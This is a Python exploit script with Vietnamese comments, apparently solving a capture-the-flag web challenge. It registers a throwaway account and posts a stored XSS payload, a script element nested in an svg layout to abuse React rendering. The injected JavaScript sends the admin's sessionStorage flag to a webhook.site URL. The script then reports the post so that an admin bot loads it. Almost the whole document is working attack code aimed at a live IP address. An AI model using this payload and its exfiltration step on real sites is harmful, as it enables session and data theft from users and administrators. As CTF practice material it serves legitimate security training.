import requests
import string
import random
import time
import json

# Thay đổi URL đích (chỉ đến cổng public web, ví dụ: http://127.0.0.1:5001 hoặc IP của server CTF)
TARGET_URL = "http://46.225.117.62:30005" 

WEBHOOK_URL = "https://webhook.site/5d917e70-64a9-4f75-8ae5-403c4376fb45"
# ============================================

def generate_random_string(length=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))

def main():
    # Sử dụng requests.Session() để tự động lưu lại Session Cookie sau khi đăng nhập
    session = requests.Session()
    
    # 1. Tạo thông tin tài khoản ngẫu nhiên
    username = generate_random_string(8)
    password = generate_random_string(10)
    email = f"{username}@attacker.com"
    
    print(f"[*] Đang tạo tài khoản: {username}:{password}")
    
    # 2. Đăng ký (Register)
    register_data = {
        "username": username,
        "email": email,
        "password": password
    }
    res_register = session.post(f"{TARGET_URL}/api/auth/register", json=register_data)
    if res_register.status_code != 201:
        print(f"[-] Đăng ký thất bại: {res_register.text}")
        return
    print("[+] Đăng ký thành công!")

    # Mặc dù API Register tự động login (login_user trong Flask), ta vẫn có thể cẩn thận gọi lại Login
    # res_login = session.post(f"{TARGET_URL}/api/auth/login", json={"username": username, "password": password})
    # print("[+] Đăng nhập thành công!")

    # 3. Tạo Payload XSS khai thác lỗi render của React (thẻ script trong svg)
    # Ta dùng new Image().src để gửi request ngầm ra ngoài mà không làm crash page
    xss_js = f"new Image().src = '{WEBHOOK_URL}/?flag=' + encodeURIComponent(sessionStorage.getItem('adminFlag'));"
    
    malicious_layout = [
        {
            "wrapper": "svg",
            "children":[
                {
                    "wrapper": "script",
                    "children": [xss_js]
                }
            ]
        }
    ]
    
    post_data = {
        "title": "Admin please read this important post!",
        "layout": malicious_layout
    }
    
    print("[*] Đang tạo bài viết chứa mã độc XSS...")
    res_post = session.post(f"{TARGET_URL}/api/posts", json=post_data)
    
    if res_post.status_code != 201:
        print(f"[-] Không thể tạo bài viết: {res_post.text}")
        return
        
    post_id = res_post.json().get("id")
    print(f"[+] Tạo bài viết thành công! Post ID: {post_id}")
    print(f"[*] Link bài viết: {TARGET_URL}/post/{post_id}")
    
    # 4. Báo cáo (Report) bài viết cho Admin Bot
    print("[*] Đang gửi Report để gọi Admin Bot truy cập...")
    report_data = {
        "postId": post_id
    }
    
    res_report = session.post(f"{TARGET_URL}/api/report", json=report_data)
    if res_report.status_code == 200:
        print("[+] Đã Report thành công!")
        print(f"\n[🚀] TUYỆT VỜI! Hãy kiểm tra Webhook của bạn tại: {WEBHOOK_URL}")
        print("[*] Vui lòng đợi khoảng 5-10 giây để Admin Bot xử lý và gửi Flag về.")
    elif res_report.status_code == 429:
        print("[-] Bị dính Rate Limit (giới hạn số lần Report). Hãy đợi một chút và chạy lại.")
    else:
        print(f"[-] Lỗi khi Report: {res_report.status_code} - {res_report.text}")

if __name__ == "__main__":
    main()